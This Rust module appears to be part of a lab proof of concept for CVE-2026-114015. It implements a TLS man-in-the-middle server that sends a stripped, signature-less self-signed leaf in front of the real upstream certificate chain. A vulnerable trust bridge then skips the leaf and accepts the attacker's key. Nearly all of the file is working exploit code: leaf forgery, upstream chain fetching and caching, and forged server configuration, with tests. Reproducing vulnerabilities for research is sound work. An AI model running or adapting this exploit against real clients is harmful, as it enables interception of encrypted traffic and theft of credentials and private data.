//! Malformed-leaf certificate generation and upstream chain fetching.
//!
//! CVE-2026-114015 is reproduced by sending `[malformed self-signed leaf,
//! genuine upstream chain...]`. The leaf keeps its `TBSCertificate` (and so
//! the attacker's SPKI) while its `signatureAlgorithm` and `signatureValue`
//! are dropped, so `SecCertificateCreateWithBytes` rejects index 0 and the
//! vulnerable bridge skips it when building the `SecTrust` chain.

use std::collections::HashMap;
use std::io;
use std::net::IpAddr;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use rustls::client::ClientConfig;
use rustls::pki_types::{CertificateDer, PrivateKeyDer, PrivatePkcs8KeyDer, ServerName};
use rustls::server::ServerConfig;
use rustls::sign::{CertifiedKey, SigningKey, SingleCertAndKey};
use tokio::net::TcpStream;
use tokio_rustls::TlsConnector;

const UPSTREAM_CONNECT_TIMEOUT: Duration = Duration::from_secs(10);

struct CachedChain {
    fetched_at: Instant,
    certs: Arc<Vec<CertificateDer<'static>>>,
}

/// Holds the malformed leaf, its signing key, and the upstream chain cache.
pub(crate) struct CertAuthority {
    malformed_leaf: CertificateDer<'static>,
    signing_key: Arc<dyn SigningKey>,
    client_config: Arc<ClientConfig>,
    chain_ttl: Duration,
    cache: Mutex<HashMap<String, CachedChain>>,
    locks: Mutex<HashMap<String, Arc<tokio::sync::Mutex<()>>>>,
}

impl CertAuthority {
    pub(crate) fn new(
        chain_ttl: Duration,
        extra_roots: &[CertificateDer<'static>],
    ) -> io::Result<Self> {
        let key_pair = rcgen::KeyPair::generate()
            .map_err(|e| io::Error::other(format!("generating ECDSA key: {e}")))?;
        let params = rcgen::CertificateParams::new(vec!["mitm.invalid".to_owned()])
            .map_err(|e| io::Error::other(format!("certificate parameters: {e}")))?;
        let cert = params
            .self_signed(&key_pair)
            .map_err(|e| io::Error::other(format!("self-signing leaf: {e}")))?;
        let malformed = malformed_leaf(cert.der().as_ref())
            .map_err(|e| io::Error::new(io::ErrorKind::InvalidData, e))?;

        let key_der = PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(key_pair.serialize_der()));
        let signing_key = rustls::crypto::ring::sign::any_supported_type(&key_der)
            .map_err(|e| io::Error::other(format!("loading signing key: {e}")))?;

        let mut roots = rustls::RootCertStore::empty();
        roots.extend(webpki_roots::TLS_SERVER_ROOTS.iter().cloned());
        for root in extra_roots {
            roots
                .add(root.clone())
                .map_err(|e| io::Error::other(format!("adding extra root: {e}")))?;
        }
        let mut client_config = ClientConfig::builder_with_provider(ring_provider())
            .with_safe_default_protocol_versions()
            .map_err(|e| io::Error::other(format!("TLS client config: {e}")))?
            .with_root_certificates(roots)
            .with_no_client_auth();
        client_config.alpn_protocols = vec![b"http/1.1".to_vec()];

        Ok(Self {
            malformed_leaf: CertificateDer::from(malformed),
            signing_key,
            client_config: Arc::new(client_config),
            chain_ttl,
            cache: Mutex::new(HashMap::new()),
            locks: Mutex::new(HashMap::new()),
        })
    }

    /// Returns a TLS client config that validates upstreams normally.
    pub(crate) fn client_config(&self) -> Arc<ClientConfig> {
        self.client_config.clone()
    }

    /// Builds the forged server config for `host:port` and returns it with the
    /// chain length sent to the client.
    pub(crate) async fn server_config(
        &self,
        host: &str,
        port: u16,
    ) -> io::Result<(Arc<ServerConfig>, usize)> {
        let upstream = self.upstream_chain(host, port).await?;
        let mut chain = Vec::with_capacity(1 + upstream.len());
        chain.push(self.malformed_leaf.clone());
        chain.extend(upstream.iter().cloned());
        let chain_len = chain.len();
        let certified = CertifiedKey::new(chain, self.signing_key.clone());
        let resolver = SingleCertAndKey::from(Arc::new(certified));
        let mut config = ServerConfig::builder_with_provider(ring_provider())
            .with_safe_default_protocol_versions()
            .map_err(|e| io::Error::other(format!("TLS server config: {e}")))?
            .with_no_client_auth()
            .with_cert_resolver(Arc::new(resolver));
        config.alpn_protocols = vec![b"http/1.1".to_vec()];
        Ok((Arc::new(config), chain_len))
    }

    async fn upstream_chain(
        &self,
        host: &str,
        port: u16,
    ) -> io::Result<Arc<Vec<CertificateDer<'static>>>> {
        let key = format!("{host}:{port}");
        if let Some(cached) = self.cached(&key) {
            return Ok(cached);
        }
        // Singleflight per host:port so concurrent connections share one fetch.
        let lock = {
            let mut locks = self.locks.lock().expect("chain locks poisoned");
            locks
                .entry(key.clone())
                .or_insert_with(|| Arc::new(tokio::sync::Mutex::new(())))
                .clone()
        };
        let _guard = lock.lock().await;
        if let Some(cached) = self.cached(&key) {
            return Ok(cached);
        }
        let certs = fetch_upstream_chain(host, port, self.client_config.clone()).await?;
        let certs = Arc::new(certs);
        let mut cache = self.cache.lock().expect("chain cache poisoned");
        cache.insert(
            key,
            CachedChain {
                fetched_at: Instant::now(),
                certs: certs.clone(),
            },
        );
        Ok(certs)
    }

    fn cached(&self, key: &str) -> Option<Arc<Vec<CertificateDer<'static>>>> {
        let cache = self.cache.lock().expect("chain cache poisoned");
        let entry = cache.get(key)?;
        if entry.fetched_at.elapsed() < self.chain_ttl {
            Some(entry.certs.clone())
        } else {
            None
        }
    }
}

#[allow(deprecated)] // ring has no post-quantum key exchange; fine for a lab build
fn ring_provider() -> Arc<rustls::crypto::CryptoProvider> {
    Arc::new(rustls::crypto::ring::default_provider())
}

async fn fetch_upstream_chain(
    host: &str,
    port: u16,
    config: Arc<ClientConfig>,
) -> io::Result<Vec<CertificateDer<'static>>> {
    let tcp = tokio::time::timeout(UPSTREAM_CONNECT_TIMEOUT, TcpStream::connect((host, port)))
        .await
        .map_err(|_| io::Error::new(io::ErrorKind::TimedOut, "upstream connect timed out"))??;
    tcp.set_nodelay(true)?;
    let name = server_name(host)?;
    let connector = TlsConnector::from(config);
    let tls = tokio::time::timeout(UPSTREAM_CONNECT_TIMEOUT, connector.connect(name, tcp))
        .await
        .map_err(|_| io::Error::new(io::ErrorKind::TimedOut, "upstream TLS timed out"))?
        .map_err(|e| io::Error::new(io::ErrorKind::InvalidData, format!("upstream TLS: {e}")))?;
    let certs = tls
        .get_ref()
        .1
        .peer_certificates()
        .ok_or_else(|| io::Error::new(io::ErrorKind::InvalidData, "upstream sent no chain"))?;
    if certs.is_empty() {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            "upstream sent an empty chain",
        ));
    }
    Ok(certs.to_vec())
}

pub(crate) fn server_name(host: &str) -> io::Result<ServerName<'static>> {
    if let Ok(ip) = host.parse::<IpAddr>() {
        return Ok(ServerName::IpAddress(ip.into()));
    }
    let host = host.trim_end_matches('.');
    ServerName::try_from(host.to_owned()).map_err(|e| {
        io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("invalid TLS name: {e}"),
        )
    })
}

/// Strips `signatureAlgorithm` and `signatureValue` from a DER certificate,
/// leaving a `SEQUENCE` whose only child is the original `TBSCertificate`.
pub(crate) fn malformed_leaf(cert_der: &[u8]) -> Result<Vec<u8>, String> {
    let (tag, content_start, content_len) = parse_tlv(cert_der, 0)?;
    if tag != 0x30 {
        return Err("certificate is not a SEQUENCE".to_owned());
    }
    if content_start + content_len != cert_der.len() {
        return Err("certificate has trailing bytes".to_owned());
    }
    let (tbs_tag, _, tbs_len) = parse_tlv(cert_der, content_start)?;
    if tbs_tag != 0x30 {
        return Err("TBSCertificate is not a SEQUENCE".to_owned());
    }
    let tbs_total = tlv_total_len(cert_der, content_start)?;
    if tbs_len == 0 || content_start + tbs_total > cert_der.len() {
        return Err("TBSCertificate length is invalid".to_owned());
    }
    let tbs_full = &cert_der[content_start..content_start + tbs_total];
    let mut out = Vec::with_capacity(1 + 4 + tbs_full.len());
    out.push(0x30);
    push_der_len(&mut out, tbs_full.len());
    out.extend_from_slice(tbs_full);
    Ok(out)
}

/// Returns `(tag, content_start, content_len)` for the TLV at `offset`.
fn parse_tlv(buf: &[u8], offset: usize) -> Result<(u8, usize, usize), String> {
    let tag = *buf.get(offset).ok_or("truncated TLV tag")?;
    let len_byte = *buf.get(offset + 1).ok_or("truncated TLV length")?;
    let (content_start, content_len) = if len_byte & 0x80 == 0 {
        (offset + 2, usize::from(len_byte))
    } else {
        let n = usize::from(len_byte & 0x7f);
        if n == 0 || n > 4 {
            return Err("unsupported DER length".to_owned());
        }
        let start = offset + 2;
        if start + n > buf.len() {
            return Err("truncated DER length".to_owned());
        }
        let mut len = 0usize;
        for &b in &buf[start..start + n] {
            len = (len << 8) | usize::from(b);
        }
        (start + n, len)
    };
    if content_start + content_len > buf.len() {
        return Err("TLV exceeds buffer".to_owned());
    }
    Ok((tag, content_start, content_len))
}

fn tlv_total_len(buf: &[u8], offset: usize) -> Result<usize, String> {
    let (_, content_start, content_len) = parse_tlv(buf, offset)?;
    Ok(content_start - offset + content_len)
}

fn push_der_len(out: &mut Vec<u8>, len: usize) {
    if len < 0x80 {
        out.push(len as u8);
    } else if len <= 0xff {
        out.push(0x81);
        out.push(len as u8);
    } else if len <= 0xffff {
        out.push(0x82);
        out.extend_from_slice(&(len as u16).to_be_bytes());
    } else if len <= 0xff_ffff {
        out.push(0x83);
        out.extend_from_slice(&(len as u32).to_be_bytes()[1..]);
    } else {
        out.push(0x84);
        out.extend_from_slice(&(len as u32).to_be_bytes());
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn malformed_leaf_keeps_only_tbs() {
        let key = rcgen::KeyPair::generate().unwrap();
        let params = rcgen::CertificateParams::new(vec!["example.com".to_owned()]).unwrap();
        let cert = params.self_signed(&key).unwrap();
        let der = cert.der().as_ref();

        let malformed = malformed_leaf(der).unwrap();
        let (tag, start, len) = parse_tlv(&malformed, 0).unwrap();
        assert_eq!(tag, 0x30);
        assert_eq!(start + len, malformed.len());
        // The only child is the TBSCertificate SEQUENCE.
        let (inner_tag, _, _) = parse_tlv(&malformed, start).unwrap();
        assert_eq!(inner_tag, 0x30);
        let inner_total = tlv_total_len(&malformed, start).unwrap();
        assert_eq!(start + inner_total, malformed.len());
        // The malformed leaf must be shorter than the original (two fields gone).
        assert!(malformed.len() < der.len());
    }

    #[test]
    fn rustls_accepts_malformed_leaf_in_certified_key() {
        let authority = CertAuthority::new(Duration::from_secs(60), &[]).unwrap();
        let chain = vec![
            authority.malformed_leaf.clone(),
            authority.malformed_leaf.clone(),
        ];
        let certified = CertifiedKey::new(chain, authority.signing_key.clone());
        let resolver = SingleCertAndKey::from(Arc::new(certified));
        let _config = ServerConfig::builder_with_provider(ring_provider())
            .with_safe_default_protocol_versions()
            .unwrap()
            .with_no_client_auth()
            .with_cert_resolver(Arc::new(resolver));
    }
}
